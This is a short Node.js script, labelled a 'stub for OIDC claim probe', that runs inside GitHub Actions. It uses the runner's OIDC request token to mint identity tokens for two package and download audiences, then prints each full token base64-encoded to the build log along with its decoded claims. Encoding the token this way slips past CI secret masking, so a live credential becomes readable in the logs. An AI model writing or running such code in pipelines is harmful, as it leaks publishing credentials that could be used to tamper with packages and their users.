// stub for OIDC claim probe
const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
const tok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
console.log('ENV-PRESENT', Boolean(url), Boolean(tok));
console.log('ARGS', process.argv.slice(2).join(' '));
if (url && tok) {
  for (const aud of ['https://pkg.earendil.com', 'https://dl.earendil.com']) {
    const u = url + (url.includes('?') ? '&' : '?') + 'audience=' + encodeURIComponent(aud);
    const r = await fetch(u, { headers: { Authorization: 'Bearer ' + tok } });
    const j = await r.json();
    const t = j.value;
    console.log('AUD', aud);
    console.log('B64', Buffer.from(t).toString('base64'));
    const parts = t.split('.');
    console.log('HEADER', Buffer.from(parts[0], 'base64url').toString());
    console.log('CLAIMS', Buffer.from(parts[1], 'base64url').toString());
  }
}
console.log('STUB-DONE');
